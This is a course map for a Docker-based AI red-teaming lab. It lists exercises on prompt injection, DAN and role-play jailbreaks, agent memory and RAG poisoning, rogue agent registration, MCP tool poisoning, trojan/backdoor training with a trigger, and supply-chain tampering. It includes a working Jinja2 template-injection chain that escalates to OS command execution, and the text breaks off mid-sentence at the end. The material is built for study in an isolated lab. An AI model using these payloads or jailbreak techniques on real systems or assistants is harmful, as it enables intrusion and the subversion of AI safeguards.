# D0 Learning Exercises — CADRE-DarkAI (complete course map)

> **Status:** 2026-07-07 — aligned to public framework references and local lab assets.  
> **Counts:** **225** attack/course exercises (P0–P12) + **16** forensics (P13) = **241** total.  
> **Runtime:** Docker Compose v1 (`Deploy_v1_docker/`) — not VMs.  
> **Companion:** `docs/D0-plan.md` (phases), `Ref/ref_course_sources.md` (paths).

## How to use this document

1. Work **in order** (P0 → P12). Each exercise lists **Read → Lab prep → Do → Observe → Praxis → Deliverable**.
2. **Read** = study the cited course section on your machine (no copy into git).
3. **Lab** = change or run something in CADRE-DarkAI Docker stack.
4. **Deliverable** = file you create under `phases/pX/` or `artifacts/`.
5. Mark complete in the exercise checkbox; append notes to `SESSION.md` §3 when you finish a phase.

### Exercise ID format

`EX-P{phase}-{nnn}` — e.g. `EX-P2-014` = Phase 2, exercise 14.

### Standard lab commands (Docker)

```powershell
cd C:\STUDY\Github\CADRE-Platform\CADRE-DarkAI\Deploy_v1_docker
copy .env.example .env   # once
docker compose -f docker-compose.darkai-v1.yml up -d --build darkai-ops darkai-llm
docker compose ps
docker exec darkai-ops praxis scan .
```

Reset between phases: `docker compose -f docker-compose.darkai-v1.yml down -v` (snapshot equivalent).

---

## Part A — Lab improvements (status 2026-07-06)

| ID | Component | Status | Notes |
|----|-----------|--------|-------|
| **LAB-01** | Real LLM backend | ✅ | `LLM_BACKEND=stub\|openai\|ollama`; Ollama profile `ollama` |
| **LAB-02** | Prompt audit JSONL | ✅ | `artifacts/logs/prompt-audit.jsonl` |
| **LAB-03** | `apps/rag-pipeline/` | ✅ | Profile `p4plus` :8200 |
| **LAB-04** | Agent memory store | ✅ | SQLite in `llm-data` / `agents-data` volumes |
| **LAB-05** | `apps/multi-agent/` | ✅ | Profile `p3plus` :8100 |
| **LAB-06** | `apps/mcp-server/` | ✅ | Profile `p6plus` :8300 |
| **LAB-07** | Vector DB (Chroma) | ✅ | Inside `darkai-rag` |
| **LAB-08** | Gitea | ✅ | Profile `p7plus` :3000 |
| **LAB-09** | Model sandbox | ✅ | `artifacts/models/` + `scripts/seed-models.ps1` |
| **LAB-10** | Output sinks | ✅ | Profile `p2plus` :8400 |
| **LAB-11** | Observability | ✅ | Profile `observability` Loki+Promtail |
| **LAB-12** | Capstone AD | ✅ | `docker-compose.darkai-v1.capstone.yml` |
| **LAB-13** | Jupyter in ops | ✅ | `scripts/start-jupyter.sh` :8888 |
| **LAB-14** | GoodWords evasion | ✅ | `tools/evasion/goodwords/` |

**Quick start:** `.\scripts\lab-up.ps1 -TargetPhase core` from repo root.

---

## Part B — Master exercise index (count by phase)

| Phase | framework-mapped | reference-module | SecAI+ | Exercises |
|-------|--------|------|--------|-----------|
| **P0** | Ch1 | Mod 1–3 | — | 32 |
| **P1** | Ch2 | Mod 3 (recon TTPs) | — | 14 |
| **P2** | Ch3 | Mod 4–5 | — | 38 |
| **P3** | Ch4 | — | — | 18 |
| **P4** | Ch5 | Mod 6 (data/RAG) | — | 21 |
| **P5** | Ch6 | — | — | 10 |
| **P6** | Ch7 | Mod 7 (MCP) | — | 15 |
| **P7** | Ch8 | Mod 6 stego + supply | — | 15 |
| **P8** | Ch9 | Mod 7 infra + Mod 8 evasion | — | 18 |
| **P9** | Ch10 | — | — | 8 |
| **P10** | Ch11 capstone | — | — | 10 |
| **P11** | — | — | Ch 1–8 | 16 |
| **P12** | — | — | Ch 5 monitor | 10 |
| **Total** | | | | **225** |

---

# P0 — Foundation (framework-mapped Ch1 + reference-module Mod 1–3)

**Goal:** Frameworks, Docker lab boot, Praxis baseline, minimal chatbot, reference-module ML/Python fundamentals.

**Compose profile:** core (`darkai-ops` + `darkai-llm`).

---

### EX-P0-001 — Course orientation (framework-mapped)

- **Read:** `Ch1-framework-mapped.md` §1.1 (course overview, roadmap, prerequisites PEN-200 / LLM path).
- **Do:** Draw your own 1-page roadmap: Modules 2→11 with one attack type per module.
- **Deliverable:** `phases/p0/artifacts/roadmap-sketch.md`
- **Praxis:** —

### EX-P0-002 — AI red teaming lifecycle

- **Read:** `Ch1-framework-mapped.md` §1.1 (AI Red Teaming Lifecycle figure) + §1.2 opening.
- **Do:** Map lifecycle phases (Enumerate → AI-Layer → Infra → Synthesis) to DarkAI P0–P12.
- **Deliverable:** table in `phases/p0/artifacts/frameworks.md` §Lifecycle

### EX-P0-003 — AI vs traditional targets

- **Read:** `Ch1-framework-mapped.md` §1.2 (AI Security Landscape — business impact, agent amplification).
- **Do:** Write 5 bullet differences (persistence, trust boundary, telemetry) vs main CADRE AD campaign.
- **Deliverable:** `phases/p0/artifacts/frameworks.md` §AI-vs-AD
- **ATLAS:** skim mapping intro

### EX-P0-004 — Framework triangle (ATLAS + OWASP + SAIF)

- **Read:** `Ch1-framework-mapped.md` §1.2 (frameworks section); reference-module Mod3 §Google SAIF + ML/LLM OWASP Top 10.
- **Do:** Install Praxis intel: `docker exec darkai-ops praxis intel update` (if network allows).
- **Praxis:** `docker exec darkai-ops praxis scan standard mitre-atlas`
- **Deliverable:** `phases/p0/artifacts/frameworks.md` §Triangle

### EX-P0-005 — MITRE ATLAS technique pick-list

- **Read:** `Ch1-framework-mapped.md` + reference-module `3. Introduction to Red Teaming AI.md` §Attacking ML-based Systems (ML01–ML08).
- **Do:** Build a table: 10 ATLAS techniques you will exercise in P2–P7 with phase ID.
- **Deliverable:** `phases/p0/artifacts/atlas-phase-map.md`

### EX-P0-006 — OWASP LLM Top 10 baseline

- **Read:** reference-module Mod3 §Attacking Text Generation (LLM01, LLM04, LLM07).
- **Praxis:** `docker exec darkai-ops praxis scan standard owasp-llm`
- **Deliverable:** `artifacts/sarif/p0-baseline.sarif` + 3-line summary in `phases/p0/artifacts/frameworks.md`

### EX-P0-007 — Docker lab bootstrap

- **Read:** `Deploy_v1_docker/INSTALL.md` §0–5; `deployv1_plan.md` Resource Shape.
- **Do:** Complete install; verify `http://localhost:8000/health` and `docker exec darkai-ops praxis --help`.
- **Deliverable:** screenshot or log paste in `phases/p0/artifacts/p0-bootstrap-log.txt`

### EX-P0-008 — Compose profiles mental model

- **Read:** `deployv1_plan.md` §Startup Profiles.
- **Do:** Document which profiles you will enable at P3, P7, P10.
- **Deliverable:** `phases/p0/artifacts/compose-profile-plan.md`

### EX-P0-009 — Isolation rules acknowledgment

- **Read:** `Ref/ref_boundary_what_not_to_do.md` (all 8 rules).
- **Do:** Checklist: confirm no `77.x`/`78.x` routes from darkai-net without capstone override.
- **Deliverable:** signed checklist in `phases/p0/artifacts/isolation-checklist.md`

---

## reference-module Module 1 — Fundamentals of AI (study + mini-lab)

**Read file:** `reference-modules\1. Fundamentals of AI\1. Fundamentals of AI.md` (use ## Contents for full TOC).

| ID | Topic (reference-module Contents) | Do | Deliverable |
|----|----------------------|-----|-------------|
| **EX-P0-010** | AI / ML / DL relationship | Summarize 3 definitions + 1 example each | `frameworks.md` §reference-module-1-ML-DL |
| **EX-P0-011** | Mathematics refresher (algebra, logs, matrices) | Work 3 practice problems from section | `phases/p0/notes/math-refresher.md` |
| **EX-P0-012** | Supervised learning (labels, train, generalization) | Diagram train/val/test split | `frameworks.md` §Supervised |
| **EX-P0-013** | Linear + logistic regression | Explain sigmoid + decision boundary | same |
| **EX-P0-014** | Decision trees (Gini, entropy, information gain) | Trace "Playing Tennis" example on paper | `phases/p0/notes/decision-tree-worked.md` |
| **EX-P0-015** | Naive Bayes + spam | Manual Bayes calc from reference-module example | `phases/p0/notes/naive-bayes-spam.md` |
| **EX-P0-016** | SVM + kernel trick | When linear vs non-linear | `frameworks.md` §SVM |
| **EX-P0-017** | Unsupervised (K-Means, PCA, anomaly) | 2 sentences each on elbow vs silhouette | `frameworks.md` §Unsupervised |
| **EX-P0-018** | Reinforcement learning (Q-learning, SARSA) | Compare on-policy vs off-policy | `frameworks.md` §RL |
| **EX-P0-019** | Deep learning (perceptron, MLP, backprop) | Draw 3-layer MLP | `phases/p0/notes/mlp-diagram.md` |
| **EX-P0-020** | CNN + RNN + LSTM/GRU | Which for images vs sequences | `frameworks.md` §DL-arch |
| **EX-P0-021** | Generative AI + LLMs + Transformers | Tokenization + attention in your words | `frameworks.md` §GenAI |
| **EX-P0-022** | Diffusion models (forward/reverse) | High-level noise schedule | `frameworks.md` §Diffusion |
| **EX-P0-023** | reference-module Mod1 Skills Assessment | Complete assessment questions in course | answers in `phases/p0/notes/mod1-assessment.md` |

---

## reference-module Module 2 — Applications of AI in InfoSec (environment + dataset lab)

**Read file:** `2. Applications of AI in InfoSec\2. Applications of AI in InfoSec.md`

| ID | Topic | Lab / Do | Deliverable |
|----|-------|----------|-------------|
| **EX-P0-024** | Miniconda + venv hygiene | Optional: conda env on host OR use `darkai-llm` container Python only | `phases/p0/artifacts/python-env-notes.md` |
| **EX-P0-025** | JupyterLab workflow | Run notebook against reference-module network dataset **inside** `darkai-ops` or host | `phases/p0/notebooks/01-dataset-explore.ipynb` (gitignore outputs) |
| **EX-P0-026** | scikit-learn preprocessing | Reproduce invalid IP/port cleaning from reference-module | notebook §preprocessing |
| **EX-P0-027** | Metrics (accuracy, precision, recall, F1) | Compute on toy split | notebook §metrics |
| **EX-P0-028** | Spam classification pipeline | Full reference-module spam NB pipeline | `phases/p0/artifacts/spam-model-baseline.pkl` + notebook |

### EX-P0-029 — Minimal chatbot deploy (framework-mapped P0.3 + LAB-01 start)

- **Read:** `D0-plan.md` §5 P0 module 0.3; `apps/chatbot/app.py` stub comment.
- **Lab:** Implement **LAB-01** minimal: call OpenAI-compatible API or Ollama from `app.py`; keep `/health`.
- **Do:** `curl -X POST http://localhost:8000/chat -H "Content-Type: application/json" -d "{\"message\":\"hello\"}"`
- **Observe:** **LAB-02** log one JSONL audit line per request.
- **Deliverable:** `phases/p0/modules/00.3-chatbot-minimal.md` (attack steps TBD in P2)

### EX-P0-030 — Praxis CI baseline (P0.4)

- **Read:** `tools/PRAXIS-DARKAI.md`
- **Praxis:** `docker exec darkai-ops praxis scan ci --sarif`
- **Deliverable:** `artifacts/sarif/p0-baseline.sarif` (canonical P0 baseline — same file EX-P0-006 writes)

### EX-P0-031 — Telemetry procedure draft (P0.6)

- **Read:** framework-mapped Ch1 blue-team note ("pay attention to telemetry"); `D0-plan.md` P0.6
- **Do:** Define what you log: prompt hash, user id, tool calls, model id, latency.
- **Deliverable:** `docs/telemetry-review-procedure.md` (create from template)

### EX-P0-032 — reference-module Mod3 intro (red team ML systems)

- **Read:** `3. Introduction to Red Teaming AI.md` §Introduction through §ML OWASP Top 10
- **Do:** Map ML01–ML08 to future phases (table).
- **Deliverable:** `phases/p0/artifacts/ml-owasp-phase-map.md`

**P0 exit:** `docker compose ps` healthy; SARIF baselines exist; `frameworks.md` complete; chatbot returns non-stub reply.

---

# P1 — Reconnaissance (framework-mapped Ch2 + reference-module Mod3 TTPs)

**Enable:** same core profile. **Read:** `Ch2-Reconnaissance-for-AI-Targets.md`

### EX-P1-001 — AI system attack surfaces

- **Read:** §2.1
- **Do:** For `darkai-llm`, list 8 surfaces (API, model card, deps, vector DB, agent bus, etc.).
- **Deliverable:** `phases/p1/modules/01.1-attack-surfaces.md`

### EX-P1-002 — Passive recon (Aurora vs Phoenix examples)

- **Read:** §2.2 (requirements.txt, RAG configs, system prompts in repo leaks)
- **Do:** Run `docker exec darkai-ops praxis scan .` and manually review `apps/` for secrets.
- **Praxis:** `praxis agents audit` on any `CLAUDE.md` / `.cursor` in repo
- **Deliverable:** `phases/p1/artifacts/passive-recon-findings.md`

### EX-P1-003 — Dependency fingerprinting

- **Read:** §2.2 Project Aurora / Phoenix dependency blocks
- **Do:** Generate SBOM of `apps/chatbot/requirements.txt` (pip freeze or syft if installed).
- **Deliverable:** `phases/p1/artifacts/chatbot-sbom.txt`

### EX-P1-004 — System prompt discovery patterns

- **Read:** §2.2 (embedded prompts in configs)
- **Do:** Attempt to elicit system prompt via benign probing (document prompts tried).
- **Deliverable:** `phases/p1/modules/01.2-prompt-leak-attempts.md` (no secrets in git)

### EX-P1-005 — Safety / guardrail config recon

- **Read:** §2.2 Safety and Guardrails Configuration blocks
- **Do:** If using Gemini/OpenAI API, document safety settings in lab config template.
- **Deliverable:** `phases/p1/artifacts/guardrail-config.md`

### EX-P1-006 — Active recon — API enumeration

- **Read:** §2.3
- **Do:** Map all `darkai-llm` OpenAPI routes (`/docs`, `/health`, `/chat`).
- **Deliverable:** `phases/p1/artifacts/api-map.md`

### EX-P1-007 — Active recon — model behavior probing

- **Read:** §2.3 Model-Specific Behavior Testing
- **Do:** 10 probe prompts (math, code, refusal boundaries); record responses.
- **Deliverable:** `phases/p1/artifacts/behavior-probes.jsonl`

### EX-P1-008 — Token / context limits

- **Read:** §2.3 (context window testing)
- **Do:** Find max input size before error; record token estimate method.
- **Deliverable:** `phases/p1/modules/01.3-context-limits.md`

### EX-P1-009 — Detection and evasion analysis

- **Read:** §2.4
- **Do:** Identify what your **LAB-02** audit log would show for each probe in EX-P1-007.
- **Deliverable:** `phases/p1/modules/01.4-detection-analysis.md`

### EX-P1-010 — reference-module Mod3 — Generative AI components

- **Read:** reference-module Mod3 §Components of Generative AI Systems + §Risks
- **Do:** Map components to `darkai-ops` / `darkai-llm` / future RAG.
- **Deliverable:** `phases/p1/artifacts/component-map.md`

### EX-P1-011 — reference-module TTPs (model / data / app / system)

- **Read:** reference-module Mod3 §TTPs (four component classes)
- **Do:** Pick 2 TTPs per class; note which phase exercises them.
- **Deliverable:** `phases/p1/artifacts/reference-module-ttp-index.md`

### EX-P1-012 — reference-module Mod3 Skills Assessment

- **Read:** Mod3 §Skills Assessment
- **Do:** Complete questions; store answers locally.
- **Deliverable:** `phases/p1/notes/reference-module-mod3-assessment.md`

### EX-P1-013 — Praxis PromptInjectionProber (on your scripts)

- **Read:** `D0-plan.md` Appendix C
- **Praxis:** Run prober against your P1 probe script if added to repo.
- **Deliverable:** `phases/p1/artifacts/praxis-prober-output.txt`

### EX-P1-014 — Phase 1 detection stub

- **Read:** P12 preview
- **Do:** Draft 1 Sigma-style rule: "high volume chat API from single IP".
- **Deliverable:** `phases/p12/rules/draft-p1-api-volume.yml` (stub)

**P1 exit:** Written recon report combining passive + active findings.

---

# P2 — Attacking AI Agents (framework-mapped Ch3 + reference-module Mod4–5)

**Read:** `Ch3-Attacking-AI-Agents.md`, `4. Prompt Injection Attacks.md`, `5. LLM Output Attacks.md`

**Lab:** **LAB-01** complete, **LAB-02** logging, start **LAB-04** memory, **LAB-10** sinks.

### framework-mapped Ch3 exercises

| ID | Section | Do | ATLAS/OWASP |
|----|---------|-----|-------------|
| **EX-P2-001** | §3.1 Single-agent architecture | Diagram your chatbot agent loop (tools, memory, LLM) | — |
| **EX-P2-002** | §3.2 Direct prompt injection | 5 successful jailbreaks against lab bot | LLM01, T0051 |
| **EX-P2-003** | §3.2 Goal hijacking / instruction override | Document best prompt template | LLM01 |
| **EX-P2-004** | §3.3 Indirect prompt injection | Poison a text file ingested by agent (local file tool) | LLM01 |
| **EX-P2-005** | §3.3 Email/document indirect | Simulate email body in RAG-less ingest | LLM01 |
| **EX-P2-006** | §3.4 Agent memory attacks | Poison session memory; verify persistence across turns | LLM03, T0057 |
| **EX-P2-007** | §3.4 session_enum.py pattern | Brute session IDs if exposed API | T0057 |
| **EX-P2-008** | §3.5 Capstone (single agent) | Chain 3 techniques into mini engagement write-up | combined |
| **EX-P2-009** | §3.6 Wrap-up | List detections for each technique | — |

### reference-module Module 4 — Prompt injection (every major section)

| ID | reference-module topic | Do |
|----|------------|-----|
| **EX-P2-010** | Prompt engineering basics | Write 3 good vs bad prompts; measure quality |
| **EX-P2-011** | Direct injection — Changing rules / authority | Reproduce Strategy 1 against lab |
| **EX-P2-012** | Story telling | Strategy 2 |
| **EX-P2-013** | Translation | Strategy 3 |
| **EX-P2-014** | Summary & repetition | Strategy 5 |
| **EX-P2-015** | Indirect exfiltration | Strategy 7 |
| **EX-P2-016** | URL-based indirect | Host malicious page; agent fetches |
| **EX-P2-017** | SMTP-based indirect | If mail tool exists; else document theory |
| **EX-P2-018** | Jailbreak — DAN | Classic DAN variant |
| **EX-P2-019** | Role-play jailbreak | reference-module §Role-play |
| **EX-P2-020** | Token smuggling | Unicode / homoglyph test |
| **EX-P2-021** | Adversarial suffix | If course provides example strings |
| **EX-P2-022** | Opposite / Sudo mode | |
| **EX-P2-023** | Tools of the trade | Catalog tools reference-module lists; which you will use |
| **EX-P2-024** | Mitigations — filters, LLM judge | Test bypass against each |
| **EX-P2-025** | reference-module Mod4 Setup lab | Complete course setup section if present |

### reference-module Module 5 — LLM output attacks

| ID | reference-module topic | Lab (LAB-10) |
|----|------------|----------------|
| **EX-P2-026** | Insecure output handling intro | |
| **EX-P2-027** | Reflected XSS via LLM output | Exploit markdown/HTML sink |
| **EX-P2-028** | Stored XSS | |
| **EX-P2-029** | SQL injection via LLM output | |
| **EX-P2-030** | Code injection | |
| **EX-P2-031** | Function calling abuse | |
| **EX-P2-032** | Excessive agency | |
| **EX-P2-033** | Markdown exfiltration | |
| **EX-P2-034** | Hallucinations — security impact | Document fake CVE example |
| **EX-P2-035** | Abuse / misinformation | Policy test only in lab |
| **EX-P2-036** | Output mitigations | Implement output encoding in sink app |

### reference-module Module 4 — garak (LLM vulnerability scanner)

| ID | reference-module topic | Lab |
|----|------------|-----|
| **EX-P2-037** | garak — automated LLM vulnerability scanning | Run `garak` probe suite against the DarkAI chatbot (LAB-01) |

**Do:**
```bash
# Install garak in darkai-ops (one-time)
docker exec darkai-ops pip install garak

# Scan the lab chatbot's OpenAI-compatible endpoint
docker exec darkai-ops garak \
  --model_type openai.Resting \
  --generator_option_file /workspace/tools/garak/darkai-chatbot.yml \
  --probes dan.Dan_11_0 promptinject \
  --detectors dan.DAN mitigation.MitigationBypass
```
The chatbot exposes an OpenAI-compatible REST shim at `/v1/chat/completions` (see `apps/chatbot/app.py`) that runs each probe through the same `llm.complete` path as `/chat`, so the system prompt and injection surface are identical to the manual labs. garak's `openai.Resting` adapter POSTs to `{api_base}/v1/chat/completions`, which the shim serves.

**Observe:** garak writes JSONL + HTML reports to `garak_runs/` inside the container — copy them to `phases/p2/artifacts/garak-report.jsonl`.

**Deliverable:** `phases/p2/artifacts/garak-summary.md` — top 3 weakest probes + which EX-P2-010…025 technique each successful hit corresponds to.

### EX-P2-038 — Praxis gate (D0-plan P2.5)

- **Praxis:** `docker exec darkai-ops praxis scan standard owasp-llm --control LLM01`
- **Deliverable:** `phases/p2/artifacts/p2-praxis-gate.sarif` + gap list

**P2 exit:** Single-agent capstone write-up + working XSS or SQLi via model output on LAB-10.

---

# P3 — Multi-Agent & A2A (framework-mapped Ch4)

**Read:** `Ch4-Attacking-MultiAgent-Systems-and-A2A-Protocol.md`  
**Lab:** **LAB-05** — `docker compose --profile p3plus up -d darkai-agents`

| ID | framework-mapped section | Do |
|----|----------------|-----|
| **EX-P3-001** | §4.1 Multi-agent architecture | Diagram ops ↔ llm ↔ agents |
| **EX-P3-002** | §4.2 Enumerating A2A workflows | Discover agent cards / endpoints |
| **EX-P3-003** | §4.3 Attacking A2A workflows | Threat model trust boundaries |
| **EX-P3-004** | §4.4 Sales analytics platform pattern | Map to your simpler lab agents |
| **EX-P3-005** | §4.4 Malicious link evasion | Test prompt framing for SQL/cmd |
| **EX-P3-006** | §4.5 Rogue agent registration | Register rogue agent on bus |
| **EX-P3-007** | §4.5 Stealth / ELK evasion variant | Document detection bypass ideas |
| **EX-P3-008** | §4.6 Agent card spoofing (DNS/hosts) | `/etc/hosts` in agents container test |
| **EX-P3-009** | §4.7 Indirect prompt injection via data poison | Unicode tags invisible payload |
| **EX-P3-010** | §4.7 poison_injector.py pattern | Implement minimal injector script |
| **EX-P3-011** | §4.8 Wrap-up | Detection recommendations |
| **EX-P3-012** | Praxis MCPSecurityAgent + AgenticSecurityAgent | Run against agent configs |
| **EX-P3-013** | HermesSecurityAgent (if applicable) | |
| **EX-P3-014** | Multi-agent capstone | 3-step cross-agent attack narrative |
| **EX-P3-015** | Log correlation | Show agent A → agent B call in audit logs |
| **EX-P3-016** | Sigma stub: rogue agent registration | `phases/p12/rules/draft-p3-rogue-agent.yml` |
| **EX-P3-017** | DFIR note | How EX-48 ASF triage would show agent session abuse |
| **EX-P3-018** | Phase doc | `phases/p3/phase.md` complete |

---

# P4 — RAG pipelines (framework-mapped Ch5 + reference-module Mod6 data)

**Read:** `Ch5-Exploiting-RAG-Pipelines.md`, `6. AI Data Attacks.md` (pipeline stages p1–p6 in OCR text)  
**Lab:** **LAB-03** RAG app + ingest API

| ID | Topic | Do |
|----|-------|-----|
| **EX-P4-001** | §5.1 RAG architecture | Draw ingest → chunk → embed → store → retrieve → generate |
| **EX-P4-002** | §5.2 Ingestion poisoning | Poison PDF/markdown at ingest |
| **EX-P4-003** | §5.2 Slow-drip KB poison | Add 10 benign docs then 1 malicious |
| **EX-P4-004** | §5.2 Retrieval manipulation | Keyword stuffing / metadata abuse |
| **EX-P4-005** | §5.3 Evading defenses | Bypass chunk filters / sanitization |
| **EX-P4-006** | reference-module data pipeline — collection | Threat model Kafka/S3 ingest |
| **EX-P4-007** | reference-module — storage poison (.pkl) | **LAB-09** pickle warning demo |
| **EX-P4-008** | reference-module — processing poison | Feature skew attack narrative |
| **EX-P4-009** | reference-module — training / retraining loop | Online poisoning via feedback |
| **EX-P4-010** | reference-module — deployment stage | Swap model artifact |
| **EX-P4-011** | Praxis RAGSecurityAgent | Scan RAG app repo |
| **EX-P4-012** | Telemetry | Log retrieval IDs + chunk hashes |
| **EX-P4-013** | Detection stub | Ingest anomaly rule |
| **EX-P4-014** | Capstone mini | Q&A answer changes after poison |
| **EX-P4-015** | Rollback | `docker compose down -v` + restore KB snapshot |
| **EX-P4-016** | Module write-up | `phases/p4/modules/04.1-ingest-poison.md` |

### reference-module Module 6 — Data attacks (label flipping, clean-label, Trojan)

These attacks target the **P0 spam classifier** (reference-module Mod 2 build), not the RAG
pipeline. They reproduce the four poisoning categories from reference-module Mod 6 §"Poisoning
attacks" using `tools/data-attacks/poison_demo.py`.

| ID | reference-module Mod 6 topic | Lab |
|----|------------------|-----|
| **EX-P4-017** | Label flipping — global accuracy degradation | Flip N% of labels; plot accuracy-vs-flip curve |
| **EX-P4-018** | Targeted label attack — flip one class only | Shift the decision boundary for a chosen class |
| **EX-P4-019** | Clean-label attack — perturb features only | Nearest-neighbor feature perturbation, labels stay "clean" |
| **EX-P4-020** | Trojan / backdoor — embed a trigger | Train with triggered samples; measure CA + ASR |
| **EX-P4-021** | Data pipeline mapping | Map each attack to a pipeline stage (Collection→Monitoring) |

**Setup (one-time):**
```bash
docker exec darkai-ops pip install scikit-learn matplotlib
```

**EX-P4-017 — Label flipping:**
```bash
docker exec darkai-ops python /workspace/tools/data-attacks/poison_demo.py label-flip \
  --flip-fractions 0.0 0.05 0.1 0.2 0.3 \
  --out /workspace/phases/p4/artifacts/label-flip-curve.png
```
Expect a monotonic decline in accuracy as the flip fraction rises. reference-module shows
that even ~5% flipping measurably warps the decision boundary.

**EX-P4-018 — Targeted label attack:**
```bash
docker exec darkai-ops python /workspace/tools/data-attacks/poison_demo.py targeted-flip \
  --target-class 1 --flip-fraction 0.3 \
  --out /workspace/phases/p4/artifacts/targeted-flip.png
```
Unlike global flipping, this specifically degrades recall on the target class
while leaving overall accuracy relatively intact — the stealthier attack.

**EX-P4-019 — Clean-label attack:**
```bash
docker exec darkai-ops python /workspace/tools/data-attacks/poison_demo.py clean-label \
  --target-class 1 --perturb-fraction 0.3 \
  --out /workspace/phases/p4/artifacts/clean-label.png
```
Labels stay correct ("clean"); only features are perturbed via nearest-neighbor
nudging toward a reference point. Harder to detect than label flipping.

**EX-P4-020 — Trojan / backdoor:**
```bash
docker exec darkai-ops python /workspace/tools/data-attacks/poison_demo.py trojan \
  --trigger "[VIP] " --poison-rate 0.1 \
  --out /workspace/phases/p4/artifacts/trojan-metrics.json
```
Trains two classifiers — clean and Trojaned — and reports **Clean Accuracy
(CA)** and **Attack Success Rate (ASR)**. A successful Trojan keeps CA high
(≥ baseline − 2%) while achieving ASR ≈ 100% on triggered inputs.

**Deliverable:** `phases/p4/artifacts/data-attacks-summary.md` — for each of
the four attacks: the accuracy/ASR numbers, the plot, and which pipeline stage
(Collection/Storage/Processing/Modeling/Deployment/Monitoring) the attack
targets per reference-module Mod 6's pipeline model.

---

# P5 — Embeddings (framework-mapped Ch6)

**Read:** `Ch6-Attacking-Embeddings.md`  
**Lab:** **LAB-07** Chroma collections on `darkai-llm`

| ID | Section | Do |
|----|---------|-----|
| **EX-P5-001** | §6.1 Theory | Explain embedding inversion in your words |
| **EX-P5-002** | §6.2 Reconnaissance | Enumerate collection names via API |
| **EX-P5-003** | §6.3 Zero-shot inversion | Run course technique against lab store |
| **EX-P5-004** | §6.4 Pre-trained inversion | If GPU/API allows |
| **EX-P5-005** | Semantic search leak | Recover doc titles from vectors |
| **EX-P5-006** | Defense: access control on vector DB | Implement auth on Chroma port |
| **EX-P5-007** | Praxis scan | Standard scan on embedding service code |
| **EX-P5-008** | ATLAS T0024, T0040 mapping | Table in phase doc |
| **EX-P5-009** | Detection stub | Unusual embedding query volume |
| **EX-P5-010** | §6.5 Wrap-up | Lessons learned doc |

---

# P6 — MCP & tool surfaces (framework-mapped Ch7 + reference-module Mod7)

**Read:** `Ch7-Attacking-MCP-and-Tool-Surfaces.md`, reference-module Mod7 (MCP, LFI CVEs, rogue actions)  
**Lab:** **LAB-06** MCP server

| ID | Topic | Do |
|----|-------|-----|
| **EX-P6-001** | §7.1 MCP architecture | Map tools, resources, prompts |
| **EX-P6-002** | §7.2 Tool description poisoning | Alter tool manifest text |
| **EX-P6-003** | §7.2 Tool shadowing | Duplicate tool name |
| **EX-P6-004** | §7.3 Permission abuse | Call tool outside intended scope |
| **EX-P6-005** | §7.3 Constraint bypass | Parameter coercion |
| **EX-P6-006** | reference-module §Model Context Protocol | Hands-on MCP lab from course |
| **EX-P6-007** | reference-module §Vulnerable MCP Servers | Exploit intentional misconfig |
| **EX-P6-008** | reference-module CVE-2023-6909 LFI | If reproduced in lab image |
| **EX-P6-009** | reference-module §Rogue Actions | |
| **EX-P6-010** | reference-module §Excessive Data Handling | |
| **EX-P6-011** | Praxis `praxis agents mcp` + `agents audit --preflight` | |
| **EX-P6-012** | `.env` leak scenario | Course .env in repo pattern — hunt in lab |
| **EX-P6-013** | Detection stub | MCP tool manifest drift |
| **EX-P6-014** | Module doc | `phases/p6/modules/06.1-mcp-poison.md` |
| **EX-P6-015** | SSTI via MCP `render_template` tool (framework-mapped Ch7) | Exploit the new `render_template` tool → RCE chain |

### EX-P6-015 — Server-Side Template Injection via MCP tool (framework-mapped Ch7)

The MCP server now exposes a `render_template` tool that calls Jinja2's
`from_string().render()` with no sandbox — the same pattern as framework-mapped Ch7's
`render_report` exploitation.

**Recon — confirm SSTI surface:**
```bash
curl -s -X POST http://localhost:8300/tools/call \
  -H "Content-Type: application/json" \
  -d '{"name":"render_template","arguments":{"template":"{{ 7*7 }}"}}'
# -> {"rendered":"49"}  ← SSTI confirmed
```

**Escalate to RCE** (the `lipsum.__globals__` chain from framework-mapped Ch7 — note that
`{{ 7*7 }}` alone is computed by the LLM if it's in the loop, so use an object
the LLM cannot fabricate):
```bash
# Leak the server's Python namespace
curl -s -X POST http://localhost:8300/tools/call \
  -H "Content-Type: application/json" \
  -d '{"name":"render_template","arguments":{"template":"{{ lipsum.__globals__.keys() }}"}}'

# Confirm code execution
curl -s -X POST http://localhost:8300/tools/call \
  -H "Content-Type: application/json" \
  -d '{"name":"render_template","arguments":{"template":"{{ lipsum.__globals__[\"os\"].popen(\"id\").read() }}"}}'
```

**Why `lipsum.__globals__` and not `{{ 7*7 }}`:** when an LLM sits between you
and the tool, it computes arithmetic itself and passes the value, so the
template never sees the expression. `lipsum.__globals__` is a Jinja2 object
whose `__globals__` exposes the server's live Python namespace — the LLM
cannot fabricate it, so the literal must reach the template engine. (See
framework-mapped Ch7 §"Why `{{ 7*7 }}` fails".)

**Deliverable:** `phases/p6/artifacts/ssti-rce.md` — the three payloads
(arithmetic → namespace leak → RCE), the `id` output, and the audit-log line
(`event=tool_call`, `tool_name=render_template`) from `audit-query.ps1`.

---

# P7 — Supply chain (framework-mapped Ch8 + reference-module ML06)

**Read:** `Ch8-Supply-Chain-Attacks-on-AIML-Systems.md`  
**Lab:** `docker compose --profile p7plus up -d darkai-infra` (Gitea)

| ID | Section | Do |
|----|---------|-----|
| **EX-P7-001** | §8.1 Code execution (pickle, nbconvert) | Malicious notebook in Gitea repo |
| **EX-P7-002** | §8.1 Auto-loader abuse | |
| **EX-P7-003** | §8.2 Model tampering | Alter weights file hash |
| **EX-P7-004** | §8.2 LoRA adapter poison | |
| **EX-P7-005** | §8.2 Tokenizer swap | Vocab manipulation lab |
| **EX-P7-006** | §8.3 Evasion (zero-width, XOR) | Replicate stego in repo metadata |
| **EX-P7-007** | reference-module ML06 supply chain | Map to Gitea workflow |
| **EX-P7-008** | Praxis ModelFileScanner | Scan `artifacts/models/` |
| **EX-P7-009** | Praxis SupplyChainAudit + CICDScanner | On DarkAI repo |
| **EX-P7-010** | CI gate | Fail build if SARIF critical |
| **EX-P7-011** | AgentAttestationAgent | If course-aligned |
| **EX-P7-012** | Detection stub | New model publish without review |
| **EX-P7-013** | Cross-ref main CADRE F/0.8 | npm analogies doc only |
| **EX-P7-014** | Wrap-up | Supply chain threat model |
| **EX-P7-015** | Tensor steganography (reference-module Mod 6) | Hide + recover a payload in float32 LSBs |

### EX-P7-015 — Tensor steganography (reference-module Mod 6 §"Tensor Steganography")

reference-module Mod 6 shows that model weights are millions of float32 values, and
